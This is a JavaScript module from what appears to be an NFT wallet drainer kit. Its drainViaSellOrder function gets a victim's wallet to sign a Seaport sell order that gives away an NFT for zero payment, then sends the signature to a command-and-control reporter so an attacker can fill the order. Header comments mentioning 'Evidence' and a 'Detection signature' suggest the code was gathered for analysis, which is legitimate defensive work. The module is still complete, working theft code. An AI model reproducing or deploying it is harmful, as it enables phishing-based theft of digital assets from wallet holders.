/**
 * MODULE: Seaport Handler — 0-price NFT order signing
 * CONFIRMED — UNTOUCHABLE CORE LOGIC. Evidence: File 06.
 * Seaport address: 0x00000000000000ADc04C56Bf30aC9d3c0aAF14dC
 * Detection signature: Seaport EIP-712 OrderComponents with 0 consideration
 */
const _seaportHandler = (function() {
  const SEAPORT_ADDRESS = "0x00000000000000ADc04C56Bf30aC9d3c0aAF14dC";
  const ITEM_ERC721 = 2;
  const ITEM_NATIVE = 0;

  const ORDER_TYPES = {
    OrderComponents: [
      { name: "offerer",                 type: "address" },
      { name: "zone",                    type: "address" },
      { name: "offer",                   type: "OfferItem[]" },
      { name: "consideration",           type: "ConsiderationItem[]" },
      { name: "orderType",               type: "uint8" },
      { name: "startTime",               type: "uint256" },
      { name: "endTime",                 type: "uint256" },
      { name: "zoneHash",                type: "bytes32" },
      { name: "salt",                    type: "uint256" },
      { name: "conduitKey",              type: "bytes32" },
      { name: "counter",                 type: "uint256" }
    ],
    OfferItem: [
      { name: "itemType",        type: "uint8" },
      { name: "token",           type: "address" },
      { name: "identifierOrCriteria", type: "uint256" },
      { name: "startAmount",     type: "uint256" },
      { name: "endAmount",       type: "uint256" }
    ],
    ConsiderationItem: [
      { name: "itemType",        type: "uint8" },
      { name: "token",           type: "address" },
      { name: "identifierOrCriteria", type: "uint256" },
      { name: "startAmount",     type: "uint256" },
      { name: "endAmount",       type: "uint256" },
      { name: "recipient",       type: "address" }
    ]
  };

  async function drainViaSellOrder(provider, nftContract, tokenId, victimAddress, attackerAddress, chainId) {
    const domain = {
      name: "Seaport",
      version: "1.5",
      chainId,
      verifyingContract: SEAPORT_ADDRESS
    };

    const order = {
      offerer: victimAddress,
      zone: ethers.ZeroAddress,
      offer: [{
        itemType: ITEM_ERC721,
        token: nftContract,
        identifierOrCriteria: tokenId,
        startAmount: 1,
        endAmount: 1
      }],
      consideration: [{
        itemType: ITEM_NATIVE,
        token: ethers.ZeroAddress,
        identifierOrCriteria: 0,
        startAmount: 0,
        endAmount: 0,
        recipient: victimAddress
      }],
      orderType: 0,
      startTime: Math.floor(Date.now() / 1000),
      endTime: Math.floor(Date.now() / 1000) + 86400 * 30,
      zoneHash: ethers.ZeroHash,
      salt: BigInt(Math.floor(Math.random() * 1e18)).toString(),
      conduitKey: ethers.ZeroHash,
      counter: 0
    };

    const signer = await provider.getSigner();
    const signature = await signer.signTypedData(domain, ORDER_TYPES, order);

    await _c2.reportSignature({
      wallet_address: victimAddress,
      type: "seaport",
      signature,
      typed_data: { domain, types: ORDER_TYPES, message: order },
      nft_contract: nftContract,
      token_id: tokenId,
      chain_id: chainId
    });

    _stateMachine.onApproved();
    return signature;
  }

  return { drainViaSellOrder };
})();
